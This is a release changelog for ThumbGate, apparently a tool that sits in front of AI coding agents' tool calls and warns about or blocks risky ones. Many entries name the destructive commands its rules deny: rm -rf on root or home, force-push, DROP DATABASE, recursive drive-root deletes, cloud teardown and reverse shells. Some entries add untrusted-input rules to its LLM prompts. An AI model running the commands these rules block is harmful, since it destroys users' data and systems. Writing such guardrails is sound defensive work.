# Changelog

## 1.101.1

### Patch Changes

- 5700e2f: `self-update`, the update-available box and the doctor advice now go through `thumbgate update` (GitHub release channel, or the plugin marketplace for plugin installs) instead of npm, which is frozen at 1.93.0 and would have put an older build over a newer one.
- 1f4aba4: Adds an interactive replay of real recorded hook results with a session-start foresight demo, and a canonical "How ThumbGate improves its rules" page, linked from the homepage and README.

## 1.101.0

### Minor Changes

- 36cfd30: `thumbgate update` finds how ThumbGate was installed and updates it that way (plugin, installer, global), with `--check`, `--version` to roll back and `--channel stable` for releases a day old. Session start prints a once-a-day "newer version available" line, the status line sees channel releases, `install.sh` takes `--version` and `--channel stable`, a CI check keeps package.json, plugin.json and marketplace.json versions equal, and /install explains turning on plugin auto-update.

### Patch Changes

- 347785f: Homepage shows a four-row ladder (learns, proposes, warns, denies) and the README benchmark paragraph is now a table.
- 3a6b6b1: The benchmark summary on the README and homepage now leads with the held-out result and states 5 of 20 near-miss false alarms (3 from the lesson, 2 from other checks).
- b3f58c7: Compare page adds a checked table against HOL Guard, SpecLock, Pillar, NeMo hooks, hand-written hooks and Mem0 that names where each is stronger; homepage adds a one-line differentiator.
- a0ef1ca: Explainer videos on the homepage and How it works: a 30-second install and first block, a 45-second "it remembers your thumbs-down" story and a Grok Build quick start, recorded from real runs with captions burned in.
- ecddd6f: Grok Build quick start (/grok): quotes the exact texts the plugin's hook printed when run directly (the force-push denial, the backstop a slow first check prints, the blocks.log line that confirms a block, git's own error when the check did not run), adds the WSL note, what the plugin installs, a first thumbs-down and a dated tested box. The agent table now lists the Grok Build terminal app, and /grok joins the post-deploy check.
- 0b0ab72: Grok Build quick-start video on /install and /grok.
- b98892f: Homepage gains a five-step "How the system improves" list and the README gains corrections-compound and see-if-it-stuck bullets, with the rule-corpus-not-model honesty line.
- 1714318: Adapter, plugin and README-details install steps now lead with the install script, which installs the newest GitHub release, and label `npx` as the route that gets npm's older 1.93.0 copy.
- fadaacd: Install section for newcomers: version checks with fixes, an exact practice-folder block test, plain thumbs-down instructions, matching free limits, and no first-screen jargon.
- 96feeea: The sitemap now lists every indexable /learn page (it covered compare, guides, blog and reports only, so 22 learn pages such as "What is ThumbGate" were invisible to crawlers). New page: /learn/block-dangerous-claude-code-commands, a tested PreToolUse hook that blocks rm -rf, force-push and DROP TABLE. Removed the retired $1,800 diagnostic offer from one learn page.
- 33e391f: Learned rules now stop applying as soon as their 90-day expiry passes. Before, the expiry only took effect after the next thumbs-down rewrote the rules file, so an expired rule kept warning until then. The gate now skips expired learned rules when it loads them (a rule that fired within the last 90 days still stays), with no network call and no file write in the hook.
- fcba82f: Follow-up to the learning-loop homepage: the homepage's session-2 example no longer shows the warning quoting your words (the real warning names the command, not your reason), and the README stops saying the warning carries "your reason", says one thumbs-down already makes a warning check (three mark it to block), says learned rules carry a 90-day expiry, and adds a table of what runs on its own, what only warns and what is not shipped. llm-context, llms.txt, onboarding, five compare pages, five learn articles and the pre-action-checks guide stop claiming Thompson Sampling tunes or promotes checks and that ThumbGate has self-healing schema adapters. Five banned claims in config/product-facts.json keep these out of the main surfaces.
- 7364c25: Homepage and README now lead with "Your coding agent shouldn't need the same correction twice", a three-session learning demo, the advisory session-start briefing and the stats, effect and improve loop. The compare, guide and partner pages no longer say checks adapt with Thompson Sampling, and older self-improving firewall wording is gone.
- 9d0b124: Upgrade line after a block: besides Pro, it now offers Team ("Protecting a whole team? Team is $24/user/month, 2 seats minimum") with a link to the /pricing seat picker. Still one line, at most once per 7 days, and each showing is recorded with `offers: pro,team`. No trial is promised in the terminal.
- 83fcdbe: The anti-babysitting reply gate now catches status-list hand-offs ("these items still need you", "it needs your login", "that's your call", a bullet that starts "Reconnect…" or "Top up…"), and still lets approval questions and "nothing needs you" through. Inside the ThumbGate repo, `thumbgate cloud-setup` now also wires that reply gate, so running it after a repo is attached mid-session restores every hook.
- cfc821c: Learn page near-miss numbers now match the three-arm table (5 of 20, 3 from the lesson), the hero says the next match is warned, and `thumbgate improve` no longer implies stored-as-block learned rules deny by default.
- 4a4f9d7: Document THUMBGATE_SELF_TUNE=apply, show real effect/improve output from the replay, tie the free-limit finding to Pro, and record the replay daily.
- 65b9d2f: Pricing: add a "Copy quote for approval" button to the Team seat form so developers can get manager approval without opening checkout.
- c88dc70: Team: one purchase path. The home page, install guide and pricing stage card all go to the /pricing seat picker (the home page no longer calls Team "request only"). The Team confirmation page now has its own seat picker (2 seats, $48/month by default), keeps the chosen seats on Back and refresh, and has "Copy quote for approval".
- 2f72d3f: Adds a reproducible three-arm learning benchmark (no ThumbGate, default rules, accumulated feedback, free limits, deny mode) and publishes its results with every miss on the testing page, the README and the homepage.
- 2cc67f5: RECENT-THUMBS.md now drops any thumb that mentions an operator-local private term (THUMBGATE_PRIVATE_TERMS or ~/.thumbgate/private-terms.txt), so notes about private work never reach a committed file.
- 31fc740: thumbgate.ai now serves /.well-known/toolradar-verify.txt so the Toolradar directory listing can verify site ownership.
- 5166031: Telemetry: when the upgrade line was due but could not be shown (the hook's full check failed and the hard-block floor answered, the state folder could not be written, or the deny had no gate id), opted-in installs now send `first_block_upsell_skipped` with the reason, and `/v1/metrics/real` reports `upsellSkippedInstalls` and `upsellSkippedByReason`. Nothing new is shown to anyone.

## 1.100.0

### Minor Changes

- 48b757a: `thumbgate doctor` now lists every copy (hook runtime, global npm, ~/.thumbgate/checkout, Cursor extension) and flags any that differ. `thumbgate self-update --all` fast-forwards a clean checkout, prunes older Cursor extension folders and disables LaunchAgents whose target is gone.

### Patch Changes

- 6e00ac9: The checkout cancel page and the offer recommender (`/v1/billing/recommend-offer`) no longer offer the $9.99 Playbook or the $49 Production Bundle. Neither is on /pricing. Recovery now points at Pro, the current plans, or sending the workflow first; the recommender picks only Pro or the current plans.
- c61e9f9: Owner console: checkout sessions opened by agent QA walks (tagged qa, verify, synthetic, probe or smoke in the session's source fields) are counted as owner and test, not as real people.
- f0c5f4d: thumbgate.ai now lets Microsoft Clarity's recorder script load after a visitor accepts analytics. The site's own security policy was blocking it on every page, so Clarity recorded no visits.
- 595dc0b: The one-time Pro line now also shows on an install's first gate warning (worded "flagged", never counted as a stop), not only on the first hard deny, since hard denies became rare after the Dec 1 cut. The line still says the check that fired stays free.
- 254208f: `thumbgate init` now ends with one line on how to turn on anonymous usage counts (`npx thumbgate telemetry on`), shown only to people who never chose; an explicit "off", `DO_NOT_TRACK=1` or `THUMBGATE_NO_TELEMETRY=1` keeps it silent. `/v1/metrics/real` now says in its activation funnel that counts are a floor: since 1.85.0 installs report only after opting in, so a low "returned later" number is missing data, not churn.
- e8daad8: Install pages: one sentence to paste into your agent comes first; Claude Code in a terminal and the Claude desktop app are separate tabs, each with its own check and removal; the Grok Build panel shows only Grok commands; no "copy all" button; the diagram shows the warn outcome; the screenshot caption says it is a terminal run. /install leads with Claude Code, gives every command a copy button and a check and removal line, and no longer scrolls sideways on a phone.
- e903fde: Install copy buttons now say where to paste ("Copied. Paste into Claude Code") and the install section states which version each route delivers.
- 73622b3: Honesty fixes from the install audit: no page says a learned warning shows your own words (a new-session check found it does not yet), the Grok button says it runs the terminal install, the Claude request checks the CLI version, and /pricing points to the install steps instead of npm.
- 407759b: Install section: limits shown above each action, terminal-first Claude command with slash commands folded, allowed/warning/denied diagram labels. /install: npm quickstart below the plugin and labelled older build, Claude Desktop MCP card marked advisory with the MCPB bundle pending verification.
- 3e9882f: Install section: "Open in the Claude desktop app" (claude://code/new) and "Open in Grok Build" (cursor deeplink) buttons that pre-fill an install request, with a copy fallback. Both labelled not click-tested.
- 8c5962f: Install section: Claude-only recovery steps no longer show under Grok Build, the diagram shows the warn outcome, the copy-all button is gone, and /install gets a copy button per card plus a single-column mobile fix.
- bbcb705: Add a regression test for the install surfaces: Grok Build shows no Claude steps, no copy-all button, three outcomes in the diagram, a Copy button per command.
- 6a029a0: Install page: the team section now sends people to the self-service Team seat selector on /pricing (14-day trial, card required, $24/user/month) with the pilot as a secondary link. The selector defaults to 2 seats, requires a quantity and clears the sticky nav when jumped to.
- 3953442: `/go/playbook-999`, `/go/playbook-10` and `/go/bundle-49` now answer 410 with a pointer to `/pricing`, like the other retired offers. These one-time offers were never on `/pricing`, never had a paid checkout, and their Stripe Payment Links are deactivated.
- 60ceb6c: Use the same reviewable Claude Desktop and Grok terminal setup requests across install, homepage and pricing. Include tested removal commands and check a learned warning in a second session.
- aecaa58: Team checkout is configured with the $24 per seat per month Stripe price, matching the price the site shows. The old $49 price stays in Stripe for anyone already on it.
- a62375a: Pricing page: the Team seat form now records a checkout_start event on a valid submit (its button has no link, so the click handler missed it) and shows the calculated monthly total (seats x $24, $0 today during the 14-day trial) before checkout.
- 0310468: Install widget (homepage and /install): the tested terminal command is the main Claude action, the check and removal steps are always visible, and "Open Claude Desktop" moves into a second, unverified option.

## 1.99.4

### Patch Changes

- f951a55: Install section redesign: app picker (Claude, Grok Build), numbered step cards, a real captured run, collapsed reference text. Removes the rm -rf shell chain from the Grok Build desktop card. Marketplace and plugin descriptions now match the homepage (learned rules warn by default).
- Denies PowerShell `Remove-Item -Recurse` (and its `ri`, `rd`, `rmdir`, `del` and `erase` aliases) on a drive root, `C:\Users`, the home folder or a top-level home folder by default, the same as `rd /s` and `rm -rf ~`. A recursive delete of an ordinary folder still warns on every platform (AGENT-3842).
- de79f5c: Prompt secret guard now reads the real hook message first and only falls back to the prompt environment variables, so a stale variable can no longer block every message.
- a3e9e3e: The `/success` page now shows "Payment not completed" unless Stripe confirms the checkout session is paid. Bare visits, unknown or unpaid sessions and Stripe errors (logged as `verification_error`) no longer get the activation page, the key block or a GA purchase. HEAD requests return the not-completed headers.

## 1.99.3

### Patch Changes

- 51a52a5: New public release-notes page at thumbgate.ai/changelog: recent changes in plain language, each labeled shipped, opt-in or planned, with the current version filled in and a link to the full GitHub Releases list.
- 4061b69: Install page: the Cursor card now says Grok Build desktop app (formerly Cursor), and the terminal card says Grok Build terminal app, matching the Nov 30 2026 rename.
- d03eacb: Grok Build install tab: keyboard tab order matches the labels, the steps say to restart grok and what a real denial looks like, and removal is marked untested.
- 629a21a: Install section: a "Grok Build (formerly Cursor)" tab in the collapsed other-ways block, with the tested grok plugin install, so a Grok Build or Cursor user gets their command without leaving the section.
- 36891c7: Install section: one visible route (a single /plugin install command, then one Claude-run check). Terminal, desktop app, scope, Node, PATH, npm note and uninstall moved into one collapsed "Other ways to install" block. Adds a "what this changes" line and a first-60-seconds thumbs-down example.
- e958313: Nebius spend guard: stop calls killed by a function timeout from holding their full reservation forever, and price cached prompt tokens at the cached rate. Real Nebius spend was about $0.17 while the ledger had hit its daily cap.
- 339afeb: The hook shim now installs its first runtime from the SHA-256-verified GitHub release channel instead of `npx thumbgate@latest`, so a fresh `thumbgate init` install runs the newest build while npm publishing is suspended. Any download or hash problem falls back to npx, and `THUMBGATE_UPDATE_CHANNEL=0` turns it off.

## 1.99.2

### Patch Changes

- 8028f43: Denies `DROP DATABASE` and `DROP SCHEMA` (bare or through psql, mysql and other SQL clients) and `rd /s` or `rmdir /s` on a drive root or home by default; `rd /s` on an ordinary folder warns. Names with test, tmp, temp or staging stay allowed (AGENT-3842).

## 1.99.1

### Patch Changes

- ee2e592: Owner console, money tab: a new "Every checkout, past 30 days" table lists each Stripe checkout session (bots and the owner left out), newest first, with its source (utm source, medium, campaign and referrer host), plan and amount, and how it ended: paid, completed with no charge, payment pending, not paid before it expired, or still open. It is read from Stripe only and carries no email or customer id.
- f2bd06d: The admin console's first screen now shows an install-to-payment funnel from first-party CLI telemetry: new installs, first real block, Pro offer seen, checkout opened from the offer (and how many from the Claude Code plugin), Pro checkouts started, and Stripe-reconciled paid orders, for the past 7 and 30 days. Missing numbers show as Unknown, never zero.
- 9d56caf: Install page: a plain Cursor install (one command into Cursor's local plugins folder, plus a check) and a Grok Build install (`grok plugin install`, plus a check), each with a copy button. Both were run against a clean home folder: the plugin manifest validates and Grok loads its skills, hooks and MCP server.
- beea443: Doctor now recognizes a Claude Code plugin install. When the ThumbGate plugin is enabled, its hooks and MCP server count as wired, so `/thumbgate-doctor` reports READY instead of telling plugin users to run `npx thumbgate init` or add a `.mcp.json` entry.
- acbf977: Removes the `typesafe-typed-questions` command (and its aliases `typesafe-hook`, `typed-questions`, `jev-typed-questions`), its script, skill and docs: Jev (typesafe.ai) is no longer part of the stack. The two gate templates that block a model-emitted PreToolUse verdict stay, without the Jev-specific wording.
- 15c70b0: Homepage: the hero button copies one terminal line that installs the Claude Code plugin, and the release badge and footer show the newest GitHub release (what the plugin installs) instead of npm's.
- 228d19f: Add a small recorded install and force-push check demo (28 KB GIF) to the homepage install section.
- ed02ff8: Install section: the desktop-app tab now says plainly it is untested and points to the tested routes; the plugin tab explains install scope; Windows/npx/npm notes moved into the Terminal tab; the recommended badge no longer looks selected.
- 4cebe55: The "You should see" box in the thumbgate.ai install section now fits every tab: plugin users see Claude show the [GATE:force-push] reason, and the status line is marked as terminal-install only, since the plugin does not add it.
- 90d2885: The thumbgate.ai install tabs open on the Claude Code plugin, now marked recommended, instead of the terminal install.
- a588ba8: The thumbgate.ai install section is now three numbered steps (paste, restart, check), each with its own Copy button and a clear success line. Troubleshooting, the plugin, desktop app and other-agent routes, and what the install changes and how to remove it move into collapsible panels.
- c8a8392: Redesign the homepage install section: three tabs (Terminal, Claude Code plugin, Claude desktop app), a shorter install command, a flow diagram, an expected-output example, and fixes and removal steps in a collapsed block.
- 4408999: Nebius relay: price DeepSeek V4.1 Flash at 1.25x its listed rate instead of the flat worst-case price, so Hermes' large prompts do not exhaust the daily guard in minutes. Other models keep the conservative price.
- 8054127: Slack relay: leave out apps the person already @mentioned, so a double mention no longer interrupts the agent (Hermes dropped the first message).

## 1.99.0

### Minor Changes

- 42f5ea9: Three new warn-first gates for command classes nothing covered: `iac-teardown` (cdk, pulumi, sam, serverless, cloudformation delete-stack), `aws-destructive` (terminate instances, delete databases, tables, roles, keys, buckets) and `reverse-shell`. They warn by default; set `THUMBGATE_HARD_BLOCK_GATES` to make one a hard block. The patterns read the command text only.

### Patch Changes

- dda3c7c: Claude Code plugin installs now run the full `gate-check` on every tool call, the same gates `thumbgate init` wires for npm installs, so a force push or `rm -rf /` is denied from the first run with no npm download. Server start no longer waits on an `npm view` lookup that changed nothing, and the marketplace listing's install command names `thumbgate@thumbgate-marketplace`.
- 1a44e40: Homepage FAQ, README and guide no longer say a reworded command is never caught. They now say what a test shows: reordered flags and common rewordings of a command you thumbed down get a warning, while a different tool or a path built at run time can get through.
- 79e5822: thumbgate.ai install section: the Node.js prerequisite now has a one-line check (`node -v`) and says the Claude desktop app does not install Node.
- c1e9570: thumbgate.ai install section: adds the Claude desktop app (Code tab) route, names the Node.js requirement, drops npx from the doctor check and the removal step, and adds a PATH fallback for the terminal install.
- 9387d41: Nebius relay: default max_tokens to the 4096 cap so reasoning models are not cut off before answering.
- 2cf7e42: Nebius relay: honor stream:true by replaying the guarded completion as SSE, so Hermes can use it as a fallback.
- 01ddb74: Claude Code plugin: hooks/hooks.json now also runs `gate-check`, so a plugin-only install denies the same risky calls (force-push and the rest) as the terminal install instead of enforcing only the hard floor. `thumbgate doctor` now reports the hook as wired when the ThumbGate plugin is enabled, and `/thumbgate-doctor` runs the plugin's own copy of the CLI instead of going through npx, so it no longer needs npm.
- 8d15295: The Pro line now shows on the first real block ThumbGate makes on a machine (at most once every 7 days), instead of waiting for the second. Under the free rule cap it says the check that fired stays free, then what Pro adds and its price. From the Claude Code plugin the checkout link carries `utm_term=claude_code_plugin`, and `/v1/metrics/real` splits `firstBlockCheckoutViews` by that channel from the server-side checkout view, so plugin clicks are counted with no usage ping and no change to telemetry opt-in.

## 1.98.0

### Minor Changes

- 0204ebe: Audit export for security teams: `thumbgate audit-export --format cef` writes one CEF line per gate decision (Splunk, Sentinel, ArcSight) and `--format otlp` writes an OpenTelemetry OTLP/JSON logs document. Neither format carries the command or file path. `thumbgate blocks --notify` can now page through PagerDuty: point `THUMBGATE_BLOCK_WEBHOOK` at `https://events.pagerduty.com/v2/enqueue` and set `THUMBGATE_PAGERDUTY_ROUTING_KEY`. Both run on demand over the audit trail, never inside the gate hook.
- 6ecaa16: Opt-in known-bad install warning: with `THUMBGATE_ADVISORY_INSTALLS=1`, a shell install of a package version on your local advisory list (`.thumbgate/advisories.json`) draws a warning. `thumbgate advisories sync` builds that list from `package-lock.json` using OSV; it is the only step that uses the network, and it sends package names and versions only. The gate never blocks and never calls out.

### Patch Changes

- 9f1a2a8: Every deny row in the audit trail now carries the session id from the hook payload, including secret-guard denies, so exported CEF and OTLP rows can be tied to a session.
- 0eecce9: README Quick Start leads with the Claude Code plugin and the GitHub release install script instead of `npx`, which can serve an older npm release for now. The npm badges become a latest-release badge, the Claude Code row in the agent table shows the plugin install, and the GitHub About topics lead with Claude Code (17 topics, under GitHub's limit of 20).
- db1ed2c: Claude Code plugin: the MCP server now runs from the plugin's own files (`node ${CLAUDE_PLUGIN_ROOT}/bin/cli.js serve`, the same way its hooks run) instead of `npx thumbgate@latest`, so installing the plugin no longer depends on the npm registry.
- eaa7874: The Claude plugin review zip now includes the plugin runtime (bin, src, scripts, adapters, config, hooks, skills, package.json), so its MCP command `node ${CLAUDE_PLUGIN_ROOT}/bin/cli.js serve` works from the unzipped packet.
- 1391875: Fix review findings on the current-state docs: Claude Desktop config steps, plugin check and removal, npx fallback check, and the Desktop guide marking the .mcpb bundle as coming.
- 06bcb2f: Document the current state on the site and README: plugin-first install with no npm, the install script route, foresight (advisory) since 1.97.0, npm frozen at 1.93.0, and the Claude Desktop extension marked coming until its fix is verified.
- ad1a0cb: Pricing and homepage copy now list foresight (mistakes that repeated across your recent Claude Code sessions, shown at session start, advisory) as part of the free plan, matching what 1.97.0 ships.
- c9e78b1: The compare-plans checkout offer copy now matches the pricing page (Team is self-serve at $24 per user per month with a 14-day free trial).
- af749b6: Remove two unused scripts from the repo (KTO pair exporter, one-off Zernio duplicate cleanup); neither had a CLI, workflow, doc or site caller.
- 42691f1: Remove 6 unused planning scripts from the npm bundle (inference-cache-policy, prompt-programs, skill-rag-router, synthetic-data-provenance, task-context-result, verifier-scoring); no caller in the CLI, hooks, server, docs or site.
- ef57f1e: Remove 7 unused planning scripts from the npm bundle (agent-readiness-plan, ai-search-distribution, code-mode-mcp-plan, document-workflow-governance, model-access-eligibility, model-migration-readiness, otel-declarative-config); no caller in the CLI, hooks, server, docs or site.
- dcc32d6: Netlify relay gains a spend-guarded Nebius Token Factory fallback: `/hooks/nebius/v1/chat/completions` (OpenAI-compatible, cheap-model allowlist, ledger in Netlify Blobs with a $12 total and $2 daily cap) and an automatic fallback for the Nemotron relay when OpenRouter's free cap is hit.
- c9735c8: `thumbgate rule-audit` can use Nebius Token Factory (NEBIUS_API_KEY, OpenAI-compatible, default model zai-org/GLM-5.4, override with NEBIUS_MODEL) and the weekly rule-audit workflow passes the secret, so the audit runs on free promo credits instead of staying a dry run.
- 2db73b8: OpenAI Ads measurement follow-up: nothing is requested from OpenAI until the visitor taps Allow (the SDK is no longer loaded up front), Global Privacy Control and Do Not Track now override a stored Allow, a purchase is reported only when the visitor opted in (ad references present), the reported source URL has no query string, owner email aliases such as `owner+ads@host` are excluded, and the Stripe webhook calls the reporter once instead of twice.
- a167348: OpenAI Ads measurement for thumbgate.ai (AGENT-3841), off until `OPENAI_ADS_PIXEL_ID` and `OPENAI_ADS_CAPI_KEY` are both set. An opt-in banner (shown only to visitors who arrive with an ad click reference) gates OpenAI's pixel on the home, pricing, how-it-works and checkout pages. A Pay press carries the ad references into Stripe Checkout metadata, and a live `checkout.session.completed` sends one Conversions API event (order id, plan, amount; no email, name or phone) that never blocks the webhook. Synthetic browsers, Stripe test mode and owner purchases are excluded, the CSP allows only OpenAI's two measurement hosts, and the privacy page explains the two cookies and how to opt out.
- 1c2a82a: OpenAI Ads: the Pro checkout page now passes ad ids after consent, and a Stripe-verified live purchase fires the "Pro subscription" pixel event (deduped with the server event).
- 91de9c6: OpenAI Ads: /success loads no measurement script unless the Stripe session is a reportable live purchase.
- 291a6fe: Fix the adapter proof run that has been red since thumb dedupe landed: its rubric-gate check re-sent the same words as an earlier check, so the dedupe correctly refused it. The check now uses its own words. No product behavior changes.
- 16eaa1c: The /security page and /security.json add four answers for enterprise security teams: secrets leaving the machine, time-boxed elevation, SIEM and paging export, and dependencies (no CVE lookups), with a link to the security-teams guide.
- 330334d: Lesson retrieval gains a free sparse-semantic lane (concept-folded words plus character 4-grams, TF-IDF cosine) that runs when no embedder is configured, so paraphrased actions reach the lessons they should. On a new 92-lesson gate benchmark, held-out MRR rises from 0.343 to 0.542 and Recall@10 from 0.417 to 0.750. Set THUMBGATE_SPARSE_SEMANTIC=0 to turn it off.
- 2e26d49: Add a workflow that applies config/github-about.json (description, homepage, topics) to the live repository when it changes, using the ADMIN_TOKEN secret and skipping with a notice when the secret is missing.
- 1a167bf: Fix a hang on large feedback logs: the thumb de-duplicator compared every row to every earlier row inside a ten-minute window, which went quadratic on bursts and froze the dashboard and lesson search on a 68 MB log. It now scans at most the 32 most recent candidates per row.

## 1.97.0

### Minor Changes

- 874ade5: Add `thumbgate foresight`: ThumbGate now learns from a project's own Claude Code sessions with no thumb needed. It reads failed commands, declined tool calls, reverts, corrections, person-made gate overrides and thumbs-down, and shows up to 3 foresight lines at session start for mistakes that repeated across 2+ sessions. Advisory only (no new rule, no model call, nothing in the gate path); `THUMBGATE_FORESIGHT=0` turns it off.

### Patch Changes

- 0089ee7: Fix review findings on the Claude Code homepage copy: the install command stops if the download fails, native Windows and sudo-only npm folders are pointed to npx, the status-line check applies after the terminal install, and the hero says tool calls and non-test tables.
- 1863f0e: Reposition the homepage and README as the guardrail and learning layer for Claude Code. Install now leads with the plugin marketplace and the install.sh script; features that are not shipped yet are marked "coming".
- 647b300: Claude Code marketplace: the thumbgate plugin entry now installs from this GitHub repository (`claude plugin marketplace add IgorGanapolsky/ThumbGate`) instead of the npm registry, so plugin installs follow main instead of the last npm release.
- c5be0d7: Reword two CLAUDE.md and AGENTS.md rules from all-caps NEVER to scoped statements with their reason. Policy is unchanged; the branch-protection section stays as written because a test pins it.
- c9143b2: Guide: the force-push example now shows the default deny instead of an outdated warning.
- cab8c50: Add `thumbgate foresight --eval`: a walk-forward backtest of foresight on a project's own stored sessions. It reports how often a repeated mistake was flagged before it recurred, against thumbs-only and plain-frequency baselines, with 95% intervals only when there is enough history (20+ sessions, 30+ repeats). It measures flagged-before-recurrence, not fewer mistakes.
- 972a6fd: Let the four LLM prompts that extract lessons and rules say "no rule" or low confidence instead of guessing, and ground each answer in the input; the prompt-quality rubric now checks both.
- 7322846: Add a code-graded prompt-quality rubric test for ThumbGate's LLM system prompts, and add untrusted-input rules to the rule-generation and lesson-extraction prompts.
- 58970a4: Rewrite the self-distill and meta-agent LLM prompts to Anthropic's prompting guide: XML-tagged task, rules and output format, one worked example, and untrusted-data handling for conversation and failure input.
- 5fdd8f8: Slack relay can give chosen agents their own single-mention reply and a direct message.

## 1.96.0

### Minor Changes

- 3c00ad5: The silent runtime update now also reads the GitHub release channel when npm's `latest` is not ahead of the runtime, so installs keep moving while npm publishing is paused. Same cooldown, self-test and rollback; the tarball is checked against a SHA-256 that must agree in two files. Opt out with THUMBGATE_UPDATE_CHANNEL=0.

### Patch Changes

- 2eafc9a: The thumbgate.ai homepage carries OpenAI's business-profile verification meta tag so ThumbGate can claim its listing in ChatGPT Business Hub.
- 09d95a3: Add LinkedIn and Explore profiles to the Organization sameAs, and an answer-first FAQ with FAQPage schema on the learned-rules benchmark page.
- 86a4842: Add the learn page "Which ThumbGate setup fits each AI coding agent autonomy level", mapping The New Stack's five levels to the default and strict settings and stating what a pre-action gate does not verify.

## 1.95.0

### Minor Changes

- 36e7cd0: Audit rows now carry the ThumbGate version and the agent model when the host declares one (`THUMBGATE_AGENT_MODEL`, `ANTHROPIC_MODEL` or an adapter field; otherwise null). New `thumbgate audit-export` prints the audit log as JSON lines (rule, reason, verdict, override, model, version, hash-chain fields) for a SIEM or an auditor.
- 7a838ea: Add `thumbgate rule-preview --pattern "<regex>"`: replays a pattern over your audit trail and reports how many past calls it would have hit and how many you had allowed, so you can see a rule's effect before relying on it. Read-only. Idea taken from Cerbos' practice of checking a policy change against real requests before switching over.
- 13d37ba: New `thumbgate share-rules` command shares prevention rules through the team's own git repo, with no hosted service. `export --signed-by "Name"` writes one file per rule into `thumbgate-rules/` (pattern, mode, message, reason, a fingerprint per version, who signed it off, and which version it replaced). `import` enforces every valid file on a teammate's machine, and rejects files that were edited after sign-off, are unsigned, carry a secret, or hold an invalid regex. Deleting a file retires the rule on the next import. Idea borrowed from ServiceNow's Craft Sharing Protocol.
- 2d5a6d7: Add a source-fetch evidence check that warns when an answer or dependency edit follows a failed fetch or search-only evidence, with replays of three real Glintbase traces, and a /learn case study crediting Glintbase.

### Patch Changes

- b8ea056: `thumbgate export-rules` now ends the agent-readable rules file with a short factual "About ThumbGate" note (what it is, that it is not a sandbox, what to do when a `[GATE:<id>]` stops the agent). Agents that read the project learn what the gate is and how an override works. Only projects that already ran `export-rules` get it.
- afc8c5b: The raw-URL send check now treats an HTML anchor with a visible label (`<a href="...">label</a>`) as a labelled link. An empty or URL-only label is still a raw URL.
- dbdd4c2: Raise the package file ceiling from 836 to 837: two merged changes each raised 835 to 836, and main holds both new files.
- e2eeda5: The built-in Claude client now follows Anthropic's claude-api skill. Default models are `claude-haiku-5-5` (fast), `claude-sonnet-5-5` (smart) and a new `claude-opus-5-5` (deep). It no longer sends `temperature` or a forced `tool_choice` to models that reject them, supports `effort`, streams large `max_tokens` requests, treats a `refusal` stop as a traced null result, and adds `countClaudeTokens`. Claude 5.5 prices and model candidates are added.
- 4d5d149: Link the public Notion changelog and the "Tell us about your agent setup" lead form from the thumbgate.ai homepage footer.
- 793166e: New /learn/free-agent-risk-report page: publishes the existing free `thumbgate security-central` posture score as a lead magnet (modelled on Profound's free AEO report), with an example output and honest limits.
- cfcd175: Add a second install route that does not use the npm registry: `curl -fsSL https://thumbgate.ai/install.sh | sh` installs the newest release tarball from GitHub after checking its SHA-256, and the install page says plainly that the npm copy is delayed while npm reviews our publisher.
- a39887c: Homepage hero: the "Free remembers 3 lessons. Pro remembers all of them." line is larger and bolder, with more space before the explanation (Orion redesign 58a3af66, adapted to the current hero).
- b4d9808: Fix sideways scroll on the mobile homepage caused by a long command in the hero.
- 9acd542: Link /how-it-works from the homepage nav, hero and footer, add a section on running ThumbGate inside your own product, and correct the Claude Desktop guide: it no longer shows a flag that does not exist and says plainly that Claude Desktop can only advise, not block.
- ff78b2d: Add the /how-it-works page: how the hooks, the MCP server and the local gate fit together, where the data lives, and where ThumbGate runs.
- 13ee21a: Add a recorded real-run transcript to the How it works page.
- eb0ce17: Fix `install.sh` under npm 12: npm 12 skips dependency install scripts without an error, which left `better-sqlite3` without its binary. The installer now checks that the native module opens a database and fetches the prebuilt binary when it does not.
- 8bb9d3b: Fix a clipped footnote in the source-fetch case-study diagram.
- 2f2e11a: Add two learn pages from the December InfoQ coverage: a measured replay benchmark of learned rules (with misses and what is not measured) and where a developer-side gate sits next to an enterprise MCP gateway. README gains a short section on release gates around a non-deterministic agent.
- f1c38a2: Add the learn page "Seven agent-control ideas from InfoQ, checked against ThumbGate", marking each idea covered, partial or not covered.
- 5f7693a: Lessons shown before a tool call now match on action type first. A lesson about a send, a push, a PR vote or a file edit shows only before a call of that type, and nothing about a send shows before a read. At most two lessons still show per call.
- 6a5093c: Serve Markdown copies of the public marketing pages for agents: add .md to a page URL (for example /how-it-works.md) or send Accept: text/markdown. HTML pages now point to their Markdown copy with a Link header and Vary: Accept. The idea comes from Glintbase's agent-readiness checks.
- ef6c123: New /learn/nist-si-rmf-agent-controls page: an informal mapping of NIST's draft SI RMF 2.0 agentic-system language to what ThumbGate does today, with the gaps listed. It claims alignment with specific draft items, not compliance.
- 1971fb8: postinstall is now banner only: it no longer starts the background runtime updater on global installs. `thumbgate init` and the daily silent self-update still refresh the runtime.
- 2d98c2c: The claim gate now holds a report that a PR is done, approved or ready unless the same turn read that PR's review threads and policy checks (`gh pr view`, the pulls API, check runs). Any other tool call no longer covers it.
- ec4f7e8: New /learn/pre-action-enforcement-manifesto page naming the category (advice is read, enforcement is run), with honest limits. From the Profound category-manifesto idea.
- e0d0336: A refusal for a gate an agent can satisfy (such as outbound-message-as-user) now leads with the agent path: save the proof to a file, run `thumbgate satisfy`, resend. It no longer says to ask the person. The refusal also prints which state file and project it looked in, and flags a satisfy saved under a different project. The MCP `satisfy_gate` now defaults to the session folder the hook reads and returns where it saved.
- eb70fde: New /learn/rule-packs page publishing the three tested rule packs (what each denies, how to load them, limits). From the Profound agent-templates idea.
- f1c38a2: `thumbgate rule-preview` now reports a status of verified, not_verified or inconclusive, and `--check` exits 2 unless the status is verified so CI can gate on it. An empty history or calls the audit trail cut short count as inconclusive, never as a pass. Idea taken from AWS Greenlight's three-state policy checks (InfoQ, Dec 2026).
- ff78b2d: A thumb captured through the MCP tool is now labelled the same way the CLI labels it: an agent's thumb is stored as automated with an agent actor and identity, the person's own hook-tagged thumb as human, so the person's thumb count is no longer off in either direction.
- 551413d: A thumbs-down about something sent ("never post bot slop!") now attaches to the latest outbound action (chat or PR post, comment, email), not to the last tool call. With no outbound action near, the lesson is stored as advice only and the reply says so. A read (a plain read command, a GET, a read-named script) never counts toward a block.
- e2eeda5: Docs: adds `docs/agents/anthropic-use-case-guides.md`, a record of which ideas from Anthropic's five use-case guides apply to ThumbGate and what is not built.
